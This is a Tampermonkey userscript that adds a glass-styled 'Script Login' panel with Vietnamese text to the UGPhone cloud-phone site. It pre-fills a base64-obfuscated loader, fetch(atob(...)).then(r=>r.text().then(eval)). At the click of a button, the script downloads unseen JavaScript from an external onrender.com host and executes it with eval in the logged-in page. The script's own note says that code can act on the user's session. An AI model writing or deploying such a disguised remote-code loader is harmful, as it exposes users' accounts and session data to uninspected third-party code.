// ==UserScript==
// @name         Cloud Manager
// @namespace    https://www.ugphone.com/
// @version      1.2.3
// @description  Glass floating Script Login panel for UGPhone
// @author       Cloud Manager
// @updateURL    https://raw.githubusercontent.com/PHON94/UI-Phong/refs/heads/main/CloudManager-Firefox-v1.2.1.user.js
// @downloadURL  https://raw.githubusercontent.com/PHON94/UI-Phong/refs/heads/main/CloudManager-Firefox-v1.2.1.user.js
// @match        https://ugphone.com/*
// @match        https://www.ugphone.com/*
// @run-at       document-idle
// @sandbox      raw
// @grant        GM_xmlhttpRequest
// @connect      file-vmos-v-vsphone.onrender.com
// ==/UserScript==

(() => {
  'use strict';

  // Run only on the intended website, even if match rules are broadened later.
  const ALLOWED_PAGE_HOSTS = new Set(['ugphone.com', 'www.ugphone.com']);
  const TRUSTED_SCRIPT_ORIGIN = 'https://file-vmos-v-vsphone.onrender.com';
  const MAX_SCRIPT_BYTES = 256 * 1024;
  const DEFAULT_LOADER = "fetch(atob('aHR0cHM6Ly9maWxlLXZtb3Mtdi12c3Bob25lLm9ucmVuZGVyLmNvbS9xbGMvdDdyZzIwNnl5dw==')).then(r=>r.text().then(eval))";

  if (!ALLOWED_PAGE_HOSTS.has(location.hostname)) return;
  if (document.getElementById('cloud-manager-floating-host')) return;

  const host = document.createElement('div');
  host.id = 'cloud-manager-floating-host';
  host.style.cssText = 'all:initial;position:fixed;left:auto;top:auto;right:16px;bottom:18px;z-index:2147483647;';
  (document.documentElement || document.body).appendChild(host);
  const shadow = host.attachShadow({ mode: 'open' });

  shadow.innerHTML = `
    <style>
      :host { all: initial; }
      * { box-sizing: border-box; }
      .launcher {
        position: relative; isolation: isolate; overflow: hidden;
        width: 54px; height: 54px; border: 1px solid rgba(226,231,255,.58);
        border-radius: 19px; display: grid; place-items: center; cursor: pointer;
        color: #fff;
        background: linear-gradient(145deg,rgba(198,177,255,.56),rgba(91,126,232,.42) 52%,rgba(65,209,231,.38));
        box-shadow: 0 12px 34px rgba(38,49,112,.36), 0 3px 12px rgba(72,194,235,.16),
          inset 0 1px 0 rgba(255,255,255,.78), inset 0 -1px 0 rgba(255,255,255,.12);
        backdrop-filter: blur(22px) saturate(185%); -webkit-backdrop-filter: blur(22px) saturate(185%);
        font: 800 19px/1 system-ui,-apple-system,"Segoe UI",sans-serif;
        -webkit-tap-highlight-color: transparent; touch-action: none; user-select: none;
        -webkit-user-select: none; cursor: grab;
        transition: box-shadow .22s ease, border-color .22s ease, transform .22s ease;
        animation: cm-launcher-glow 4.8s ease-in-out infinite;
      }
      .launcher::before {
        content: ""; position: absolute; inset: 1px; z-index: -1; border-radius: inherit;
        background: linear-gradient(135deg,rgba(255,255,255,.42),transparent 42%,rgba(255,255,255,.07));
        pointer-events: none;
      }
      .launcher::after {
        content: ""; position: absolute; top: -35%; bottom: -35%; left: -80%; width: 48%;
        z-index: 0; pointer-events: none; opacity: 0;
        background: linear-gradient(105deg,transparent,rgba(255,255,255,.35),transparent);
        transform: skewX(-18deg); animation: cm-sheen 6.5s ease-in-out infinite;
      }
      .launcher .cloud { position: relative; z-index: 1; }
      .launcher:hover { border-color:rgba(255,255,255,.82); box-shadow:0 15px 38px rgba(38,49,112,.42),inset 0 1px 0 rgba(255,255,255,.88); }
      .launcher.dragging { cursor: grabbing; transform:scale(1.04); animation:none; }
      .launcher:focus-visible, button:focus-visible, textarea:focus-visible {
        outline: 2px solid #80e4ff; outline-offset: 3px;
      }
      .launcher .cloud { filter: drop-shadow(0 2px 4px rgba(0,0,0,.2)); }
      .panel {
        position: absolute; right: 0; bottom: 68px; width: min(360px, calc(100vw - 24px));
        max-height: min(76vh, 560px); overflow: auto; padding: 16px;
        border: 1px solid rgba(220,228,255,.34); border-radius: 21px;
        color: #f3f5ff;
        background: linear-gradient(145deg,rgba(44,54,91,.76),rgba(17,25,49,.78) 48%,rgba(16,34,57,.72));
        box-shadow: 0 22px 65px rgba(0,0,0,.42), 0 4px 18px rgba(92,113,220,.14),
          inset 0 1px 0 rgba(255,255,255,.34), inset 0 -1px 0 rgba(255,255,255,.07);
        backdrop-filter: blur(30px) saturate(175%); -webkit-backdrop-filter: blur(30px) saturate(175%);
        font: 13px/1.45 system-ui,-apple-system,"Segoe UI",sans-serif;
        transform-origin: bottom right;
        animation: cm-panel-in .24s cubic-bezier(.2,.75,.25,1) both;
      }
      .panel.is-entering { animation: cm-panel-in .24s cubic-bezier(.2,.75,.25,1) both; }
      .panel.is-closing { animation: cm-panel-out .15s ease-in both; pointer-events:none; }
      .panel::before {
        content: ""; position: absolute; inset: 0; border-radius: inherit; pointer-events: none;
        background: radial-gradient(ellipse at 0% 0%,rgba(184,166,255,.19),transparent 48%),
          radial-gradient(ellipse at 100% 0%,rgba(91,213,245,.12),transparent 42%),
          linear-gradient(135deg,rgba(255,255,255,.10),transparent 34%,rgba(255,255,255,.025));
        background-size: 140% 140%; animation: cm-glass-drift 10s ease-in-out infinite alternate;
      }
      .panel > * { position: relative; z-index: 1; }
      .panel::-webkit-scrollbar { width: 6px; }
      .panel::-webkit-scrollbar-thumb { border-radius: 8px; background:rgba(190,204,255,.22); }
      .panel[hidden] { display: none; }
      @keyframes cm-panel-in {
        from { opacity:0; transform:translateY(10px) scale(.965); filter:blur(5px); }
        to { opacity:1; transform:translateY(0) scale(1); filter:blur(0); }
      }
      @keyframes cm-panel-out {
        from { opacity:1; transform:translateY(0) scale(1); filter:blur(0); }
        to { opacity:0; transform:translateY(6px) scale(.98); filter:blur(3px); }
      }
      @keyframes cm-launcher-glow {
        0%,100% { box-shadow:0 12px 34px rgba(38,49,112,.34),0 3px 12px rgba(72,194,235,.13),inset 0 1px 0 rgba(255,255,255,.78),inset 0 -1px 0 rgba(255,255,255,.12); }
        50% { box-shadow:0 14px 38px rgba(78,73,165,.42),0 4px 17px rgba(72,194,235,.22),inset 0 1px 0 rgba(255,255,255,.86),inset 0 -1px 0 rgba(255,255,255,.12); }
      }
      @keyframes cm-sheen {
        0%,65%,100% { left:-80%; opacity:0; }
        72% { opacity:.8; }
        88% { left:135%; opacity:0; }
      }
      @keyframes cm-glass-drift {
        from { background-position:0% 0%; opacity:.82; }
        to { background-position:100% 100%; opacity:1; }
      }
      .header { display:flex; align-items:center; gap:10px; margin-bottom:14px; }
      .mark { width:37px; height:37px; flex:none; display:grid; place-items:center; border-radius:13px;
        border:1px solid rgba(255,255,255,.38);
        background:linear-gradient(135deg,rgba(181,148,255,.82),rgba(75,205,244,.66));
        color:#fff; font-weight:900; font-size:16px;
        box-shadow:0 6px 20px rgba(130,106,255,.25),inset 0 1px 0 rgba(255,255,255,.58);
        animation:cm-mark-breathe 3.8s ease-in-out infinite; }
      @keyframes cm-mark-breathe { 0%,100% { box-shadow:0 6px 20px rgba(130,106,255,.22),inset 0 1px 0 rgba(255,255,255,.58); } 50% { box-shadow:0 8px 25px rgba(130,106,255,.38),inset 0 1px 0 rgba(255,255,255,.72); } }
      .brand { flex:1; min-width:0; }
      .brand h2 { padding:0; margin:0; font-size:15px; font-weight:750; letter-spacing:-.25px; }
      .brand p { margin:2px 0 0; color:#9ba8ca; font-size:9px; letter-spacing:1.2px; }
      .close { width:30px; height:30px; border:1px solid rgba(205,215,255,.24); border-radius:10px;
        background:rgba(255,255,255,.10); color:#e3eaff; font-size:17px; cursor:pointer;
        box-shadow:inset 0 1px 0 rgba(255,255,255,.16); backdrop-filter:blur(12px); -webkit-backdrop-filter:blur(12px);
        transition:transform .18s ease,background .18s ease,border-color .18s ease; }
      .close:hover { transform:rotate(90deg); background:rgba(255,255,255,.17); border-color:rgba(255,255,255,.42); }
      .section-title { display:flex; align-items:center; justify-content:space-between; margin:0 1px 9px; }
      .section-title strong { font-size:13px; }
      .tag { padding:4px 7px; border:1px solid rgba(150,225,255,.28); border-radius:20px;
        color:#b4f0ff; background:rgba(83,215,241,.11); font-size:8px; letter-spacing:.8px;
        box-shadow:inset 0 1px 0 rgba(255,255,255,.12); }
      .desc { margin:0 1px 11px; color:#9ba8ca; font-size:10px; }
      textarea { width:100%; min-height:92px; resize:vertical; display:block; padding:11px 12px;
        border:1px solid rgba(188,202,255,.24); border-radius:13px; outline:none;
        background:rgba(5,11,25,.42); color:#edf2ff;
        box-shadow:inset 0 2px 8px rgba(0,0,0,.13),inset 0 1px 0 rgba(255,255,255,.07);
        backdrop-filter:blur(14px); -webkit-backdrop-filter:blur(14px);
        font:11px/1.55 ui-monospace,SFMono-Regular,Consolas,monospace; }
      textarea:focus { border-color:rgba(156,135,255,.65); box-shadow:0 0 0 3px rgba(139,118,255,.12); }
      .actions { display:grid; grid-template-columns:1fr 1fr; gap:8px; margin-top:9px; }
      button { font:650 11px/1.2 system-ui,-apple-system,"Segoe UI",sans-serif; }
      .btn { min-height:38px; padding:9px 10px; border-radius:11px; cursor:pointer; }
      .primary { grid-column:1 / -1; border:1px solid rgba(255,255,255,.24); color:white;
        background:linear-gradient(110deg,rgba(151,119,255,.88),rgba(77,157,232,.82));
        box-shadow:0 7px 20px rgba(117,92,233,.25),inset 0 1px 0 rgba(255,255,255,.30);
        backdrop-filter:blur(12px); -webkit-backdrop-filter:blur(12px); }
      .secondary { border:1px solid rgba(206,218,255,.20); color:#e5eaff;
        background:rgba(255,255,255,.085); box-shadow:inset 0 1px 0 rgba(255,255,255,.11);
        backdrop-filter:blur(12px); -webkit-backdrop-filter:blur(12px); }
      .btn { transition:transform .18s ease,border-color .18s ease,filter .18s ease,box-shadow .18s ease; }
      .btn:not(:disabled):hover { transform:translateY(-2px); filter:brightness(1.08); }
      .primary:not(:disabled):hover { box-shadow:0 10px 25px rgba(117,92,233,.34),inset 0 1px 0 rgba(255,255,255,.38); }
      .btn:not(:disabled):active { transform:translateY(1px) scale(.985); filter:brightness(1.12); }
      .secondary:hover { border-color:rgba(215,227,255,.42); background:rgba(255,255,255,.12); }
      .btn:disabled { opacity:.55; cursor:wait; }
      .note { margin-top:11px; padding:9px 10px; border:1px solid rgba(243,205,125,.19);
        border-radius:11px; color:#e4d7b7; background:rgba(243,189,77,.075);
        box-shadow:inset 0 1px 0 rgba(255,255,255,.06); font-size:9px; line-height:1.5; }
      .status { min-height:15px; margin-top:9px; color:#b6c3e5; font-size:10px; }
      .status.error { color:#ff9aaa; }
      .status.ok { color:#79e6bd; }
      @media (prefers-reduced-motion: reduce) {
        *,*::before,*::after { animation:none !important; transition:none !important; scroll-behavior:auto !important; }
      }
    </style>
    <button class="launcher" id="launcher" type="button" title="Mở Cloud Manager" aria-label="Mở Cloud Manager" aria-expanded="false">
      <span class="cloud">CM</span>
    </button>
    <section class="panel" id="panel" role="dialog" aria-label="Cloud Manager" hidden>
      <div class="header">
        <div class="mark">CM</div>
        <div class="brand"><h2>Cloud Manager</h2><p>UGPHONE · SCRIPT LOGIN</p></div>
        <button class="close" id="close" type="button" aria-label="Đóng">×</button>
      </div>
      <div class="section-title"><strong>Login bằng Script</strong><span class="tag">SCRIPT</span></div>
      <p class="desc">Dán chuỗi loader của bạn, sau đó bấm Tải & chạy ngay.</p>
      <textarea id="loader" spellcheck="false" autocomplete="off" autocapitalize="off" placeholder="Dán chuỗi fetch(atob('...')) vào đây"></textarea>
      <div class="actions">
        <button class="btn primary" id="run" type="button">▶ Tải & chạy ngay</button>
        <button class="btn secondary" id="paste" type="button">▣ Paste</button>
        <button class="btn secondary" id="clear" type="button">Xóa</button>
      </div>
      <div class="note"><b>Lưu ý:</b> Script tải từ máy chủ sẽ chạy trong trang UGPhone và có thể thao tác trên phiên đăng nhập. Chỉ chạy mã từ nguồn bạn tin cậy.</div>
      <div class="status" id="status" role="status" aria-live="polite"></div>
    </section>
  `;

  const $ = (id) => shadow.getElementById(id);
  const launcher = $('launcher');
  const panel = $('panel');
  const loader = $('loader');
  const status = $('status');
  const runButton = $('run');
  let statusTimer = 0;

  loader.value = DEFAULT_LOADER;

  function setStatus(message, type = '') {
    status.textContent = message;
    status.className = `status${type ? ` ${type}` : ''}`;
  }

  let panelCloseTimer = 0;

  function togglePanel(force) {
    const isOpen = !panel.hidden && !panel.classList.contains('is-closing');
    const shouldOpen = typeof force === 'boolean' ? force : !isOpen;
    clearTimeout(panelCloseTimer);

    launcher.setAttribute('aria-expanded', String(shouldOpen));
    launcher.setAttribute('aria-label', shouldOpen ? 'Đóng Cloud Manager' : 'Mở Cloud Manager');

    if (shouldOpen) {
      panel.hidden = false;
      panel.classList.remove('is-closing');
      if (!window.matchMedia('(prefers-reduced-motion: reduce)').matches) {
        // Restart the entrance animation when the panel is opened again.
        panel.classList.remove('is-entering');
        void panel.offsetWidth;
        panel.classList.add('is-entering');
      }
      setTimeout(() => loader.focus(), 30);
    } else if (!panel.hidden) {
      panel.classList.remove('is-entering');
      if (window.matchMedia('(prefers-reduced-motion: reduce)').matches) {
        panel.hidden = true;
      } else {
        panel.classList.add('is-closing');
        panelCloseTimer = setTimeout(() => {
          panel.hidden = true;
          panel.classList.remove('is-closing');
        }, 155);
      }
    }
  }

  // Drag the floating launcher with mouse or touch. The panel follows its icon.
  let dragState = null;
  let suppressLauncherClick = false;

  function clamp(value, min, max) {
    return Math.min(Math.max(value, min), Math.max(min, max));
  }

  function placeHost(left, top) {
    const rect = launcher.getBoundingClientRect();
    const width = rect.width || 54;
    const height = rect.height || 54;
    const safeLeft = clamp(left, 6, window.innerWidth - width - 6);
    const safeTop = clamp(top, 6, window.innerHeight - height - 6);

    host.style.left = `${safeLeft}px`;
    host.style.top = `${safeTop}px`;
    host.style.right = 'auto';
    host.style.bottom = 'auto';

    // Keep the panel inside the viewport and attached to the launcher.
    const alignRight = safeLeft + width / 2 >= window.innerWidth / 2;
    const openUp = safeTop + height / 2 >= window.innerHeight / 2;
    panel.style.left = alignRight ? 'auto' : '0';
    panel.style.right = alignRight ? '0' : 'auto';
    panel.style.bottom = openUp ? '68px' : 'auto';
    panel.style.top = openUp ? 'auto' : '68px';
  }

  launcher.addEventListener('pointerdown', (event) => {
    if (event.button !== undefined && event.button !== 0) return;
    const rect = host.getBoundingClientRect();
    dragState = {
      pointerId: event.pointerId,
      startX: event.clientX,
      startY: event.clientY,
      left: rect.left,
      top: rect.top,
      moved: false
    };
    try { launcher.setPointerCapture(event.pointerId); } catch {}
  });

  launcher.addEventListener('pointermove', (event) => {
    if (!dragState || event.pointerId !== dragState.pointerId) return;
    const dx = event.clientX - dragState.startX;
    const dy = event.clientY - dragState.startY;
    if (!dragState.moved && Math.hypot(dx, dy) < 6) return;
    dragState.moved = true;
    suppressLauncherClick = true;
    launcher.classList.add('dragging');
    placeHost(dragState.left + dx, dragState.top + dy);
    event.preventDefault();
  });

  function finishDrag(event) {
    if (!dragState || (event && event.pointerId !== dragState.pointerId)) return;
    const moved = dragState.moved;
    dragState = null;
    launcher.classList.remove('dragging');
    if (moved) {
      suppressLauncherClick = true;
      setTimeout(() => { suppressLauncherClick = false; }, 0);
    }
  }

  launcher.addEventListener('pointerup', finishDrag);
  launcher.addEventListener('pointercancel', finishDrag);
  launcher.addEventListener('lostpointercapture', finishDrag);
  window.addEventListener('resize', () => {
    const rect = host.getBoundingClientRect();
    if (host.style.left !== 'auto' && host.style.left !== '') placeHost(rect.left, rect.top);
  });

  launcher.addEventListener('click', (event) => {
    if (suppressLauncherClick) {
      event.preventDefault();
      event.stopPropagation();
      suppressLauncherClick = false;
      return;
    }
    togglePanel();
  });
  $('close').addEventListener('click', () => togglePanel(false));
  document.addEventListener('keydown', (event) => {
    if (event.key === 'Escape' && !panel.hidden) togglePanel(false);
  });

  $('paste').addEventListener('click', async () => {
    try {
      if (!navigator.clipboard?.readText) throw new Error('Trình duyệt không cấp quyền đọc clipboard. Hãy dán thủ công vào ô nhập.');
      const text = await navigator.clipboard.readText();
      if (!text.trim()) throw new Error('Clipboard đang trống.');
      loader.value = text;
      loader.focus();
      setStatus('Đã dán chuỗi loader.', 'ok');
    } catch (error) {
      setStatus(error?.message || 'Không thể đọc clipboard. Hãy thử Ctrl+V hoặc thao tác Dán của trình duyệt.', 'error');
      loader.focus();
    }
  });

  $('clear').addEventListener('click', () => {
    loader.value = '';
    setStatus('Đã xóa chuỗi loader.', 'ok');
    loader.focus();
  });

  function extractUrl(raw) {
    const value = String(raw || '').trim();
    if (!value) throw new Error('Hãy dán chuỗi loader trước.');
    const match = value.match(/atob\s*\(\s*(['"])([A-Za-z0-9+/=]+)\1\s*\)/);
    let decoded = '';
    if (match) {
      try { decoded = atob(match[2]); }
      catch { throw new Error('Chuỗi Base64 không hợp lệ.'); }
    } else if (/^https:\/\//i.test(value)) {
      decoded = value;
    } else {
      throw new Error('Không nhận diện được chuỗi atob hoặc URL HTTPS.');
    }

    let parsed;
    try { parsed = new URL(decoded); }
    catch { throw new Error('URL trong loader không hợp lệ.'); }
    if (parsed.protocol !== 'https:' || parsed.origin !== TRUSTED_SCRIPT_ORIGIN) {
      throw new Error('Chỉ chấp nhận URL HTTPS từ máy chủ script đã cấu hình.');
    }
    if (parsed.username || parsed.password) throw new Error('URL không được chứa thông tin đăng nhập.');
    return parsed.href;
  }

  function fetchTrustedScript(url) {
    return new Promise((resolve, reject) => {
      GM_xmlhttpRequest({
        method: 'GET',
        url,
        anonymous: true,
        redirect: 'error',
        timeout: 20000,
        headers: { 'Cache-Control': 'no-cache' },
        onload(response) {
          try {
            if (response.status < 200 || response.status >= 300) {
              throw new Error(`Máy chủ trả về HTTP ${response.status}.`);
            }
            if (response.finalUrl && new URL(response.finalUrl).origin !== TRUSTED_SCRIPT_ORIGIN) {
              throw new Error('Máy chủ chuyển hướng sang nguồn khác.');
            }
            const source = String(response.responseText || '');
            if (!source.trim()) throw new Error('Máy chủ trả về script rỗng.');
            if (new TextEncoder().encode(source).byteLength > MAX_SCRIPT_BYTES) {
              throw new Error('Script vượt quá giới hạn 256 KB.');
            }
            if (/<!doctype\s+html|<html[\s>]/i.test(source.slice(0, 500))) {
              throw new Error('Máy chủ trả về HTML thay vì JavaScript.');
            }
            resolve(source);
          } catch (error) { reject(error); }
        },
        onerror() { reject(new Error('Không thể kết nối máy chủ script.')); },
        ontimeout() { reject(new Error('Yêu cầu tải script đã hết thời gian.')); },
        onabort() { reject(new Error('Yêu cầu tải script đã bị hủy.')); }
      });
    });
  }

  async function runScript() {
    if (runButton.disabled) return;
    runButton.disabled = true;
    runButton.textContent = 'Đang tải & chạy…';
    setStatus('Đang tải script…');
    try {
      if (!ALLOWED_PAGE_HOSTS.has(location.hostname)) throw new Error('Chỉ chạy trên website UGPhone.');
      const url = extractUrl(loader.value);
      const source = await fetchTrustedScript(url);
      setStatus('Đang thực thi…');

      // @sandbox raw asks Tampermonkey to execute this userscript in the page world.
      // No returned value or script output is displayed in the panel.
      const pageEval = window.eval;
      const executionResult = pageEval.call(window, source);
      if (executionResult && typeof executionResult.then === 'function') {
        await Promise.race([
          executionResult,
          new Promise((_, reject) => setTimeout(() => reject(new Error('Script chạy quá thời gian chờ.')), 30000))
        ]);
      }
      setStatus('Đã gửi lệnh chạy script.', 'ok');
      clearTimeout(statusTimer);
      statusTimer = setTimeout(() => setStatus(''), 1800);
    } catch (error) {
      setStatus(error?.message || 'Không thể tải hoặc chạy script.', 'error');
    } finally {
      runButton.disabled = false;
      runButton.textContent = '▶ Tải & chạy ngay';
    }
  }

  runButton.addEventListener('click', runScript);
})();
